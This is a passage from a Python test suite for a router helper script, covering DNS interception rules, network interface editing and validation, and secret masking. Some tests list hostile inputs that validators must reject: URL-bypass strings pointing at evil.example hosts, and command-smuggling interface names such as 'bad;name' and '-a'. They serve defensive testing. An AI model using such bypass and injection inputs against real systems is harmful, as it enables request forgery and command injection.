        nft_dir = self.root / 'nftables'
        nft_dir.mkdir()
        (nft_dir / '34-pilot-dns53.nft').write_text('chain pilot_dns_redirect { }\n')
        self._write_uci(self._hijack('custom', enabled='0'))
        result = self.run_helper(
            'set-dns',
            stdin='ru=195.208.4.1\nglobal=198.51.100.1\nredirect53=1\n',
        )
        self.assertEqual(result.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db['firewall.custom.enabled'], '1')
        self.assertEqual(db['firewall.custom.name'], 'Intercept-DNS')
        self.assertNotIn('firewall.dnshijack', db)
        self.assertFalse((nft_dir / '34-pilot-dns53.nft').exists())
        self.assertEqual((self.root / 'fw4-dns53-present').read_text(), '0\n')
        out = self.run_helper('dns').stdout
        self.assertEqual(self._dns_flag(out), '1')

    def test_set_dns_on_creates_ipv4_and_ipv6_sections_when_none_exist(self):
        (self.root / 'nftables').mkdir()
        result = self.run_helper(
            'set-dns',
            stdin='ru=195.208.4.1\nglobal=198.51.100.1\nredirect53=1\n',
        )
        self.assertEqual(result.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        for section, family in (('dnshijack', 'ipv4'), ('dnshijack6', 'ipv6')):
            self.assertEqual(db[f'firewall.{section}'], 'redirect')
            self.assertEqual(db[f'firewall.{section}.src'], 'lan')
            self.assertEqual(db[f'firewall.{section}.src_dport'], '53')
            self.assertEqual(db[f'firewall.{section}.dest_port'], '53')
            self.assertEqual(db[f'firewall.{section}.target'], 'DNAT')
            self.assertEqual(db[f'firewall.{section}.family'], family)
            self.assertEqual(db[f'firewall.{section}.enabled'], '1')
            self.assertNotIn(f'firewall.{section}.dest_ip', db)
        self.assertIn(db['firewall.dnshijack.name'], ('Intercept-DNS', 'Intercept-DNS6'))
        self.assertFalse((self.root / 'nftables' / '34-pilot-dns53.nft').exists())
        self.assertIn(['reload'], self.logged_commands('fw4'))

    def test_set_dns_on_does_not_overwrite_a_taken_dnshijack_name(self):
        self._write_uci({
            'network.lan.ipaddr': '192.168.1.1',
            **self._hijack('dnshijack', enabled='1', dest_ip='192.168.1.50'),
            'firewall.dnshijack6': 'rule',
            'firewall.dnshijack6.name': 'keep-me',
        })
        result = self.run_helper(
            'set-dns',
            stdin='ru=195.208.4.1\nglobal=198.51.100.1\nredirect53=1\n',
        )
        self.assertEqual(result.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db['firewall.dnshijack.dest_ip'], '192.168.1.50')
        self.assertEqual(db['firewall.dnshijack.enabled'], '1')
        self.assertEqual(db['firewall.dnshijack6'], 'rule')
        self.assertEqual(db['firewall.dnshijack6.name'], 'keep-me')
        created = [
            key for key, value in db.items()
            if key.startswith('firewall.cfg') and '.' not in key[len('firewall.'):] and value == 'redirect'
        ]
        self.assertGreaterEqual(len(created), 2)
        for key in created:
            self.assertEqual(db[f'{key}.src'], 'lan')
            self.assertEqual(db[f'{key}.family'] in ('ipv4', 'ipv6'), True)
            self.assertNotIn(f'{key}.dest_ip', db)

    def test_set_dns_without_redirect_leaves_firewall_and_nft_file(self):
        nft_dir = self.root / 'nftables'
        nft_dir.mkdir()
        (nft_dir / '34-pilot-dns53.nft').write_text('chain pilot_dns_redirect { }\n')
        self._write_uci(self._hijack('lan53', enabled='0'))
        self.write_wan_ifstatus(
            up=True, l3_device='pppoe-wan', address='100.64.0.10',
            nexthop='100.64.0.1', dns=['195.208.4.1'],
        )
        result = self.run_helper('set-dns', stdin='global=198.51.100.1\n')
        self.assertEqual(result.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db['firewall.lan53.enabled'], '0')
        self.assertTrue((nft_dir / '34-pilot-dns53.nft').exists())
        self.assertEqual(self.logged_commands('fw4'), [])

    def test_set_dns_reports_failure_when_fw4_reload_fails(self):
        self.env['FW4_FAIL'] = '1'
        result = self.run_helper(
            'set-dns',
            stdin='ru=195.208.4.1\nglobal=198.51.100.1\nredirect53=1\n',
            ok=False,
        )
        self.assertIn('fw4 reload failed', result.stderr)
        self.assertNotEqual(result.stdout.strip(), 'ok')

    def _same_device_http(self, url, ip):
        helper = self.helper.read_text()
        start = helper.find('# BEGIN same_device_http\n')
        end = helper.find('# END same_device_http\n')
        self.assertGreater(start, 0)
        self.assertGreater(end, start)
        body = helper[start:end]
        script = body + '\nsame_device_http "$1" "$2"\n'
        result = subprocess.run(['/bin/sh', '-c', script, 'sh', url, ip], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        return result.stdout.strip()

    def test_same_device_http_accepts_only_that_literal_address(self):
        good = 'http://10.0.0.5/icon.png'
        self.assertEqual(self._same_device_http(good, '10.0.0.5'), good)
        self.assertEqual(self._same_device_http('http://10.0.0.5:8080/a.jpg?x=1', '10.0.0.5'), 'http://10.0.0.5:8080/a.jpg?x=1')
        v6 = 'http://[fe80::1]/icon.png'
        self.assertEqual(self._same_device_http(v6, 'fe80::1'), v6)
        rejected = [
            'http://10.0.0.9/icon.png',
            'http://evil.example/icon.png',
            'http://10.0.0.5.evil/icon.png',
            'http://10.0.0.5@evil.example/icon.png',
            'https://10.0.0.5/icon.png',
            'http://010.0.0.5/icon.png',
            'http://2130706433/icon.png',
            'http://10.0.0.5',
            'http://10.0.0.5:99999/icon.png',
            'http://[::ffff:10.0.0.5]/icon.png',
            'http://10.0.0.5/icon.png#frag',
            'http://10.0.0.5\\@evil/icon.png',
            'http://user:pass@10.0.0.5/icon.png',
        ]
        for url in rejected:
            with self.subTest(url=url):
                self.assertEqual(self._same_device_http(url, '10.0.0.5'), '')
        self.assertEqual(self._same_device_http(v6, '10.0.0.5'), '')

    def test_clients_json_keeps_same_device_icon_and_dhcp_fingerprint(self):
        # 2026-10-23T12:00:00Z, matching the date mock, so devinfo_refresh skips the probe.
        mac = '00:11:22:33:44:55'
        now = '1792756800'
        icon = 'http://10.0.0.5/icon.png'
        foreign = 'http://192.0.2.9/secret.png'
        (self.root / 'pilot-devinfo').write_text(
            f'{mac}\t{now}\t\tSpeaker\t\t\tAcme\tSpeaker 1\tMediaRenderer\t{icon}\n'
            f'aa:bb:cc:dd:ee:ff\t{now}\t\tOther\t\t\tEvil\tBox\tMediaRenderer\t{foreign}\n'
        )
        (self.root / 'pilot-dhcp-vendor').write_text(f'{mac}\tandroid-dhcp-14\t1,3,6,15\n')
        leases = self.root / 'leases'
        leases.write_text(f'0 {mac} 10.0.0.5 speaker *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        result = self.run_helper('clients-json')
        payload = json.loads(result.stdout)
        by_mac = {row['mac']: row for row in payload['clients']}
        self.assertEqual(by_mac[mac]['dhcp_vendor_class'], 'android-dhcp-14')
        self.assertEqual(by_mac[mac]['dhcp_options_fingerprint'], '1,3,6,15')
        self.assertEqual(by_mac[mac]['upnp_icon_url'], icon)
        self.assertEqual(by_mac[mac]['upnp_model'], 'Speaker 1')
        self.assertEqual(by_mac[mac]['ip'], '10.0.0.5')
        self.assertFalse(by_mac[mac]['is_random_mac'])
        self.assertEqual(by_mac['aa:bb:cc:dd:ee:ff']['upnp_icon_url'], '')
        self.assertTrue(by_mac['aa:bb:cc:dd:ee:ff']['is_random_mac'])
        self.assertNotIn('clients-json', (self.root / 'pilot-cmdlog').read_text() if (self.root / 'pilot-cmdlog').exists() else '')

    def test_device_info_pipe_and_readonly_commands_stay(self):
        mac = '00:11:22:33:44:55'
        (self.root / 'pilot-devinfo').write_text(
            f'{mac}\t1792756800\tMac16,10\tKitchen\tairplay\t\t\t\t\thttp://10.0.0.5/icon.png\n'
        )
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        result = self.run_helper('device-info')
        line = next(l for l in result.stdout.splitlines() if l.startswith(mac))
        self.assertEqual(line.split('|')[1], 'Mac16,10')
        self.assertEqual(len(line.split('|')), 9)
        self.assertTrue(result.stdout.strip().endswith('vendor_hook=0'))
        source = (ROOT / 'Sources/RouterPilotKit/Model/RouterHelperScript.swift').read_text()
        self.assertIn('status|health|probe|devices|domains|leases|dns|stats|wifi-air|device-info|clients-json|', source)
        hook = self.run_helper('set-vendor-hook', 'on')
        self.assertIn('ok', hook.stdout)
        script = (self.root / 'hotplug' / 'dhcp' / '40-pilot-vendor').read_text()
        self.assertIn('DNSMASQ_REQUESTED_OPTIONS', script)
        self.assertIn('DNSMASQ_VENDOR_CLASS', script)

    def test_upnp_description_fetch_is_bounded_and_same_host(self):
        source = self.helper.read_text()
        fetch = source.split('fetch_upnp_description()', 1)[1].split('\n}', 1)[0]
        self.assertNotIn(' -L', fetch)
        self.assertNotIn('--location', fetch)
        self.assertIn('--max-redirs 0', fetch)
        self.assertIn('head -c 65536', fetch)
        self.assertIn('same_device_http', fetch)

    def test_device_toggle_keeps_direct_exception_semantics(self):
        for rel in (
            'Sources/RouterPilotKit/Views/DesktopDevices.swift',
            'Sources/RouterPilotKit/Views/MobileDevices.swift',
        ):
            text = (ROOT / rel).read_text()
            self.assertIn('Всегда напрямую', text)
            self.assertIn('setBypass(d, on: on)', text)
            self.assertNotIn('setBypass(d, on: !on)', text)
            self.assertNotIn('туннел', text)

    def test_iface_list_json_output(self):
        (self.root / 'sys-net' / 'br-lan' / 'statistics').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'br-lan' / 'statistics' / 'rx_bytes').write_text('1048576\n')
        (self.root / 'sys-net' / 'br-lan' / 'statistics' / 'tx_bytes').write_text('524288\n')
        uci_config = {
            "network.loopback": "interface",
            "network.loopback.proto": "static",
            "network.loopback.ipaddr": "127.0.0.1",
            "network.loopback.netmask": "255.0.0.0",
            "network.loopback.device": "lo",
            "network.lan": "interface",
            "network.lan.proto": "static",
            "network.lan.ipaddr": "192.168.1.1",
            "network.lan.netmask": "255.255.255.0",
            "network.lan.device": "br-lan",
            "network.wan": "interface",
            "network.wan.proto": "dhcp",
            "network.wan.device": "eth0",
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"],
            "firewall.@zone[1].name": "wan",
            "firewall.@zone[1].network": ["wan"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        result = self.run_helper('iface-list')
        data = json.loads(result.stdout)
        self.assertIsInstance(data, list)
        by_name = {item['name']: item for item in data}
        self.assertIn('loopback', by_name)
        self.assertIn('lan', by_name)
        self.assertIn('wan', by_name)

        wan = by_name['wan']
        self.assertEqual(wan['proto'], 'dhcp')
        self.assertEqual(wan['zone'], 'wan')
        self.assertFalse(wan['isVPN'])
        self.assertTrue(wan['protection']['isDefaultGateway'])
        self.assertFalse(wan['protection']['canDelete'])
        self.assertTrue(wan['protection']['canDown'])
        self.assertIn('default_gateway', wan['protection']['reasons'])

        lan = by_name['lan']
        self.assertEqual(lan['proto'], 'static')
        self.assertEqual(lan['ipAddress'], '192.168.1.1')
        self.assertEqual(lan['netmask'], '255.255.255.0')
        self.assertEqual(lan['zone'], 'lan')
        self.assertEqual(lan['rxBytes'], 1048576)
        self.assertEqual(lan['txBytes'], 524288)
        self.assertTrue(lan['protection']['isSystemCore'])
        self.assertFalse(lan['protection']['canDelete'])
        self.assertIn('system_core', lan['protection']['reasons'])

        loopback = by_name['loopback']
        self.assertEqual(loopback['proto'], 'static')
        self.assertTrue(loopback['protection']['isSystemCore'])
        self.assertFalse(loopback['protection']['canDown'])
        self.assertFalse(loopback['protection']['canDelete'])

    def test_iface_up_success_and_invalid_name(self):
        result = self.run_helper('iface-up', 'wan')
        self.assertEqual(result.stdout.strip(), 'ok')
        # Invalid name returns exit code 1
        res_bad = self.run_helper('iface-up', 'bad;name', ok=False)
        self.assertEqual(res_bad.returncode, 1)
        self.assertIn('bad interface name', res_bad.stderr)
        # Empty name returns exit code 1
        res_empty = self.run_helper('iface-up', ok=False)
        self.assertEqual(res_empty.returncode, 1)

    def test_active_interface_reads_ubus_dump_once(self):
        ubus = self.bin / 'ubus'
        ubus.write_text(
            "#!/bin/sh\n"
            "printf '%s\\n' ubus >> \"$FIXTURE_ROOT/ubus-calls\"\n"
            "printf '%s\\n' '{\"interface\":[{\"interface\":\"lan\",\"device\":\"br-lan\",\"l3_device\":\"br-lan\"}]}'\n"
        )
        ubus.chmod(0o755)
        jsonfilter = self.bin / 'jsonfilter'
        jsonfilter.write_text(
            "#!/usr/bin/env python3\n"
            "import json, re, sys\n"
            "expr = sys.argv[sys.argv.index('-e') + 1] if '-e' in sys.argv else ''\n"
            "data = json.load(sys.stdin)\n"
            "match = re.search(r\"@\\.(l3_device|device)='([^']*)'\", expr)\n"
            "if not match:\n"
            "    sys.exit(0)\n"
            "field, want = match.group(1), match.group(2)\n"
            "for iface in data.get('interface', []):\n"
            "    if iface.get(field) == want:\n"
            "        print(iface.get('interface', ''))\n"
            "        break\n"
        )
        jsonfilter.chmod(0o755)
        self.env['SSH_CLIENT'] = '192.0.2.50 1 22'
        self.env['IP_ROUTE_GET_DEV'] = 'br-lan'
        (self.root / 'uci.json').write_text(json.dumps({
            "network.lan": "interface",
            "network.lan.device": "br-lan",
            "network.guest": "interface",
            "network.guest.device": "eth1",
        }))
        (self.root / 'ubus-calls').unlink(missing_ok=True)
        blocked = self.run_helper('iface-down', 'lan', ok=False)
        self.assertEqual(blocked.returncode, 2)
        calls = (self.root / 'ubus-calls').read_text().splitlines()
        self.assertEqual(calls, ['ubus'])

    def test_iface_commands_reject_ifup_flag_names(self):
        # OpenWrt ifup/ifdown treat a leading dash as their own flag.
        # `-a` would bring every interface up or down.
        res_up = self.run_helper('iface-up', '-a', ok=False)
        self.assertEqual(res_up.returncode, 1)
        self.assertIn('bad interface name', res_up.stderr)
        self.assertFalse((self.root / 'sys-net' / '-a').exists())
        res_down = self.run_helper('iface-down', '-a', ok=False)
        self.assertEqual(res_down.returncode, 1)
        self.assertIn('bad interface name', res_down.stderr)
        res_restart = self.run_helper('restart-vpn', '-a', ok=False)
        self.assertEqual(res_restart.returncode, 1)
        self.assertIn('bad interface', res_restart.stderr)
        self.assertFalse((self.root / 'sys-net' / '-a').exists())

    def test_iface_down_active_connection_blocked_with_exit_2(self):
        self.env['SSH_CLIENT'] = '192.168.1.50 55555 22'
        self.env['IP_ROUTE_GET_DEV'] = 'br-lan'
        uci_config = {
            "network.lan": "interface",
            "network.lan.device": "br-lan",
            "network.guest": "interface",
            "network.guest.device": "eth1"
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        # Active session interface 'lan' must fail with exit code 2
        res_lan = self.run_helper('iface-down', 'lan', ok=False)
        self.assertEqual(res_lan.returncode, 2)
        self.assertIn('error: cannot disable active connection interface (lan)', res_lan.stderr)

        # Loopback must fail with exit code 2
        res_loop = self.run_helper('iface-down', 'loopback', ok=False)
        self.assertEqual(res_loop.returncode, 2)
        self.assertIn('error: cannot disable system interface (loopback)', res_loop.stderr)

        # Non-active interface 'guest' should succeed
        res_guest = self.run_helper('iface-down', 'guest')
        self.assertEqual(res_guest.stdout.strip(), 'ok')

    def test_iface_delete_blocked_for_active_and_system(self):
        self.env['SSH_CLIENT'] = '192.168.1.50 55555 22'
        self.env['IP_ROUTE_GET_DEV'] = 'br-lan'
        uci_config = {
            "network.lan": "interface",
            "network.lan.device": "br-lan",
            "network.loopback": "interface",
            "network.loopback.device": "lo",
            "network.guest": "interface",
            "network.guest.device": "eth1",
            "firewall.@zone[0].name": "guest",
            "firewall.@zone[0].network": ["guest"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        # Active interface 'lan' cannot be deleted (exit code 2)
        res_lan = self.run_helper('iface-delete', 'lan', ok=False)
        self.assertEqual(res_lan.returncode, 2)
        self.assertIn('error: cannot delete active connection interface (lan)', res_lan.stderr)

        # System interface 'loopback' cannot be deleted (exit code 2)
        res_loop = self.run_helper('iface-delete', 'loopback', ok=False)
        self.assertEqual(res_loop.returncode, 2)
        self.assertIn('error: cannot delete system interface (loopback)', res_loop.stderr)

        # Custom interface 'guest' deletion succeeds
        res_guest = self.run_helper('iface-delete', 'guest')
        self.assertEqual(res_guest.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.guest', db)

    def test_iface_set_create_new_section(self):
        uci_config = {
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"],
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        self.env['PILOT_SKIP_RELOAD'] = '1'

        res = self.run_helper(
            'iface-set',
            'guest',
            stdin="create=1\nproto=static\nzone=lan\nenabled=0\n",
        )
        self.assertEqual(res.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.guest.proto'), 'static')
        self.assertEqual(db.get('network.guest.zone'), 'lan')
        self.assertEqual(db.get('network.guest.enabled'), '0')

        dup = self.run_helper(
            'iface-set',
            'guest',
            stdin="create=1\nproto=dhcp\nzone=lan\n",
            ok=False,
        )
        self.assertEqual(dup.returncode, 1)
        self.assertIn('interface exists', dup.stderr)

        missing_proto = self.run_helper(
            'iface-set',
            'iot',
            stdin="create=1\nzone=lan\n",
            ok=False,
        )
        self.assertEqual(missing_proto.returncode, 1)
        self.assertIn('proto required', missing_proto.stderr)

    def test_iface_set_strict_validation_and_secret_masking(self):
        uci_config = {
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        # Valid configuration
        payload = (
            "proto=static\n"
            "ipaddr=192.168.2.1\n"
            "netmask=255.255.255.0\n"
            "gateway=192.168.2.254\n"
            "metric=100\n"
            "mtu=1500\n"
            "enabled=1\n"
            "dns=1.1.1.1 8.8.8.8\n"
            "username=testuser\n"
            "password=supersecretpassword123\n"
            "macaddr=aa:bb:cc:dd:ee:ff\n"
            "zone=lan\n"
            "mssfix=1\n"
        )
        res = self.run_helper('iface-set', 'lan', stdin=payload)
        self.assertEqual(res.stdout.strip(), 'ok')

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.lan.proto'), 'static')
        self.assertEqual(db.get('network.lan.ipaddr'), '192.168.2.1')
        self.assertEqual(db.get('network.lan.netmask'), '255.255.255.0')
        self.assertEqual(db.get('network.lan.gateway'), '192.168.2.254')
        self.assertEqual(db.get('network.lan.metric'), '100')
        self.assertEqual(db.get('network.lan.mtu'), '1500')
        self.assertEqual(db.get('network.lan.enabled'), '1')
        self.assertEqual(db.get('network.lan.dns'), '1.1.1.1 8.8.8.8')
        self.assertEqual(db.get('network.lan.username'), 'testuser')
        self.assertEqual(db.get('network.lan.password'), 'supersecretpassword123')
        self.assertEqual(db.get('network.lan.macaddr'), 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(db.get('network.lan.zone'), 'lan')
        self.assertEqual(db.get('network.lan.mssfix'), '1')

        # Check cmdlog masks args and does not leak password
        cmdlog_file = self.root / 'pilot-cmdlog'
        self.assertTrue(cmdlog_file.exists())
        cmdlog_content = cmdlog_file.read_text()
        self.assertIn('cmd=iface-set | args=(hidden)', cmdlog_content)
        self.assertNotIn('supersecretpassword123', cmdlog_content)

        # Invalid proto rejected
        res_proto = self.run_helper('iface-set', 'lan', stdin="proto=invalidproto\n", ok=False)
        self.assertEqual(res_proto.returncode, 1)

        # Invalid IP rejected
        res_ip = self.run_helper('iface-set', 'lan', stdin="ipaddr=999.999.999.999\n", ok=False)
        self.assertEqual(res_ip.returncode, 1)

        # Invalid metric rejected
        res_metric = self.run_helper('iface-set', 'lan', stdin="metric=70000\n", ok=False)
        self.assertEqual(res_metric.returncode, 1)

        # Invalid key rejected
        res_key = self.run_helper('iface-set', 'lan', stdin="unsupported_key=value\n", ok=False)
        self.assertEqual(res_key.returncode, 1)
        self.assertIn('bad key: unsupported_key', res_key.stderr)

    def test_iface_set_dhcpv6_and_reqprefix_and_ipv6_dns(self):
        uci_config = {
            "network.wan6": "interface",
            "network.wan6.proto": "dhcpv6",
            "firewall.@zone[0].name": "wan",
            "firewall.@zone[0].network": ["wan6"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        payload = (
            "proto=dhcpv6\n"
            "reqprefix=auto\n"
            "dns=2001:4860:4860::8888 2606:4700:4700::1111\n"
            "enabled=1\n"
        )
        res = self.run_helper('iface-set', 'wan6', stdin=payload)
        self.assertEqual(res.stdout.strip(), 'ok')

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.wan6.proto'), 'dhcpv6')
        self.assertEqual(db.get('network.wan6.reqprefix'), 'auto')
        self.assertEqual(db.get('network.wan6.dns'), '2001:4860:4860::8888 2606:4700:4700::1111')

        # Invalid reqprefix rejected
        res_prefix = self.run_helper('iface-set', 'wan6', stdin="reqprefix=99\n", ok=False)
        self.assertEqual(res_prefix.returncode, 1)

        # Invalid IPv6 DNS rejected
        res_dns = self.run_helper('iface-set', 'wan6', stdin="dns=2001:::1\n", ok=False)
        self.assertEqual(res_dns.returncode, 1)

        # iface-list includes reqprefix and IPv6 DNS
        list_res = self.run_helper('iface-list')
        data = json.loads(list_res.stdout)
        wan6_item = next(item for item in data if item['name'] == 'wan6')
        self.assertEqual(wan6_item['proto'], 'dhcpv6')
        self.assertEqual(wan6_item['reqprefix'], 'auto')
        self.assertEqual(wan6_item['dnsServers'], ['2001:4860:4860::8888', '2606:4700:4700::1111'])

    def test_iface_list_dns_only_from_interface_config(self):
        # #34: dnsmasq forwards and provider-learned DNS are not interface DNS.
        db = {
            "network.lan": "interface",
            "network.lan.proto": "static",
            "network.lan.ipaddr": "192.168.1.1",
            "network.lan.netmask": "255.255.255.0",
            "network.lan.device": "br-lan",
            "network.wan": "interface",
            "network.wan.proto": "dhcp",
            "network.wan.device": "eth1",
            "dhcp.@dnsmasq[0].server": ["/ru/77.88.8.8", "/su/77.88.8.8", "/xn--p1ai/77.88.8.8", "1.1.1.1"],
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"],
            "firewall.@zone[1].name": "wan",
            "firewall.@zone[1].network": ["wan"],
        }
        (self.root / 'uci.json').write_text(json.dumps(db))
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        data = json.loads(self.run_helper('iface-list').stdout)
        for item in data:
            with self.subTest(iface=item['name']):
                self.assertEqual(item['dnsServers'], [])
                self.assertFalse(any('/' in d for d in item['dnsServers']))

        db = json.loads((self.root / 'uci.json').read_text())
        db['network.wan.dns'] = '8.8.8.8'
        (self.root / 'uci.json').write_text(json.dumps(db))
        data = json.loads(self.run_helper('iface-list').stdout)
        by_name = {item['name']: item for item in data}
        self.assertEqual(by_name['wan']['dnsServers'], ['8.8.8.8'])
        self.assertEqual(by_name['lan']['dnsServers'], [])

    def test_iface_list_cidr_and_advanced_fields(self):
        uci_config = {
            "network.lan": "interface",
            "network.lan.proto": "static",
            "network.lan.ipaddr": "192.168.1.1/24",
            "network.lan.broadcast": "192.168.1.255",
            "network.lan.ip6addr": "2001:db8::1/64",
            "network.lan.ip6gw": "2001:db8::ff",
            "network.lan.ip6prefix": "2001:db8::/64",
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        res = self.run_helper('iface-list')
        data = json.loads(res.stdout)
        lan = next(item for item in data if item['name'] == 'lan')
        self.assertEqual(lan['ipAddress'], '192.168.1.1')
        self.assertEqual(lan['netmask'], '255.255.255.0')
        self.assertEqual(lan['broadcast'], '192.168.1.255')
        self.assertEqual(lan['ip6Address'], '2001:db8::1/64')
        self.assertEqual(lan['ip6Gateway'], '2001:db8::ff')
        self.assertEqual(lan['ip6Prefix'], '2001:db8::/64')

    def test_iface_set_advanced_fields_and_clearing_overrides(self):
        uci_config = {
            "network.wan": "interface",
            "network.wan.proto": "static",
            "network.wan.ipaddr": "10.0.0.2",
            "network.wan.netmask": "255.255.255.0",
            "network.wan.gateway": "10.0.0.1",
            "network.wan.broadcast": "10.0.0.255",
            "network.wan.ip6gw": "fe80::1",
            "firewall.@zone[0].name": "wan",
            "firewall.@zone[0].network": ["wan"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        payload = (
            "gateway=\n"
            "broadcast=\n"
            "ip6gw=\n"
            "ip6addr=2001:db8::1/64\n"
            "ip6prefix=2001:db8::/64\n"
        )
        res = self.run_helper('iface-set', 'wan', stdin=payload)
        self.assertEqual(res.stdout.strip(), 'ok')

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.wan.gateway', db)
        self.assertNotIn('network.wan.broadcast', db)
        self.assertNotIn('network.wan.ip6gw', db)
        self.assertEqual(db.get('network.wan.ip6addr'), '2001:db8::1/64')
        self.assertEqual(db.get('network.wan.ip6prefix'), '2001:db8::/64')

        # Invalid broadcast rejected
        res_bcast = self.run_helper('iface-set', 'wan', stdin="broadcast=999.999.999.999\n", ok=False)
        self.assertEqual(res_bcast.returncode, 1)

        # Invalid ip6addr rejected
        res_ip6 = self.run_helper('iface-set', 'wan', stdin="ip6addr=2001:::1\n", ok=False)
        self.assertEqual(res_ip6.returncode, 1)

        # Invalid ip6gw rejected
        res_ip6gw = self.run_helper('iface-set', 'wan', stdin="ip6gw=not-an-ipv6\n", ok=False)
        self.assertEqual(res_ip6gw.returncode, 1)

        # Invalid ip6prefix rejected
        res_ip6pfx = self.run_helper('iface-set', 'wan', stdin="ip6prefix=2001:db8::/200\n", ok=False)
        self.assertEqual(res_ip6pfx.returncode, 1)

    def test_iface_set_password_validation_and_rejections(self):
        uci_config = {
            "firewall.@zone[0].name": "lan",
            "firewall.@zone[0].network": ["lan"]
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))

        # Passwords with letters 'r', 'n', special characters, quotes must all be accepted
        passwords = [
            "admin",
            "secret",
            "p@ssword_with_r_and_n",
            "quote'word\"special$",
            "complex!@#$%^&*()_+-=~`[]{}:;,.<>?",
        ]
        for pw in passwords:
            payload = f"proto=static\nipaddr=192.168.2.1\nnetmask=255.255.255.0\npassword={pw}\n"
            res = self.run_helper('iface-set', 'lan', stdin=payload)
            self.assertEqual(res.stdout.strip(), 'ok')
            db = json.loads((self.root / 'uci.json').read_text())
            self.assertEqual(db.get('network.lan.password'), pw)

        # If dash is available, explicitly verify POSIX ash pattern matching accepts passwords with 'r' and 'n'
        dash = shutil.which('dash')
        if dash:
            res_dash = subprocess.run(
                [dash, str(self.helper), 'iface-set', 'lan'],
                input="password=admin_secret_runner\n",
                capture_output=True, text=True, env=self.env, timeout=10
            )
            self.assertEqual(res_dash.returncode, 0, res_dash.stderr)
            self.assertEqual(res_dash.stdout.strip(), 'ok')

    def test_legacy_force_migration_in_helper(self):
        # Issue #17: Legacy force=awg0/awg1 file must be removed and migrated_from reported
        force_file = self.router / 'force'
        force_file.write_text('awg0\n')
        self.assertTrue(force_file.exists())

        res_health = self.run_helper('health')
        self.assertFalse(force_file.exists(), "health must clear legacy force file")
        self.assertIn('force=\n', res_health.stdout)
        self.assertIn('migrated_from=awg0\n', res_health.stdout)

        # Status also reports empty force and migrated_from=awg0
        res_status = self.run_helper('status')
        self.assertIn('force=\n', res_status.stdout)
        self.assertIn('migrated_from=awg0\n', res_status.stdout)

        # Applying a mode clears the migration file
        (self.root / 'nftables').mkdir(exist_ok=True)
        (self.root / 'active').write_text('awg0\n')
        self.run_helper('set-mode', 'auto')
        res_status_after = self.run_helper('status')
        self.assertNotIn('migrated_from=', res_status_after.stdout)

    def test_zapret_installed_disentangled_from_running(self):
        # Issue #16: zapret_installed (capability) vs zapret (running state)
        # Case A: Not installed, but rogue process running
        self.env['PIDOF_ALIVE'] = 'crond nfqws2'
        res_health = self.run_helper('health')
        self.assertIn('zapret_installed=0\n', res_health.stdout)
        self.assertIn('zapret=1\n', res_health.stdout)

        res_status = self.run_helper('status')
        self.assertIn('zapret_installed=0\n', res_status.stdout)
        self.assertIn('zapret=1\n', res_status.stdout)

        res_settings = self.run_helper('settings')
        self.assertIn('zapret_installed=0\n', res_settings.stdout)

        res_caps = self.run_helper('caps')
        self.assertIn('zapret_installed=0\n', res_caps.stdout)

        # Case B: Installed via init script, but not running
        self.env['PIDOF_ALIVE'] = 'crond'
        z_init = self.root / 'services' / 'zapret2'
        z_init.write_text('#!/bin/sh\nexit 0\n')
        z_init.chmod(0o755)

        res_health2 = self.run_helper('health')
        self.assertIn('zapret_installed=1\n', res_health2.stdout)
        self.assertIn('zapret=0\n', res_health2.stdout)

        res_status2 = self.run_helper('status')
        self.assertIn('zapret_installed=1\n', res_status2.stdout)
        self.assertIn('zapret=0\n', res_status2.stdout)

        res_settings2 = self.run_helper('settings')
        self.assertIn('zapret_installed=1\n', res_settings2.stdout)

        res_caps2 = self.run_helper('caps')
        self.assertIn('zapret_installed=1\n', res_caps2.stdout)

        # Case C: Installed and running
        self.env['PIDOF_ALIVE'] = 'crond nfqws2'
        res_health3 = self.run_helper('health')
        self.assertIn('zapret_installed=1\n', res_health3.stdout)
        self.assertIn('zapret=1\n', res_health3.stdout)

        # Case D: Installed via /opt/zapret2/nfq2/nfqws2
        z_init.unlink()
        z_bin = self.root / 'zapret' / 'nfq2' / 'nfqws2'
        z_bin.parent.mkdir(parents=True, exist_ok=True)
        z_bin.write_text('#!/bin/sh\nexit 0\n')
        z_bin.chmod(0o755)

        res_health4 = self.run_helper('health')
        self.assertIn('zapret_installed=1\n', res_health4.stdout)

    def test_client_rates_calculation_and_zero_traffic(self):
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        leases = self.root / 'dhcp.leases'
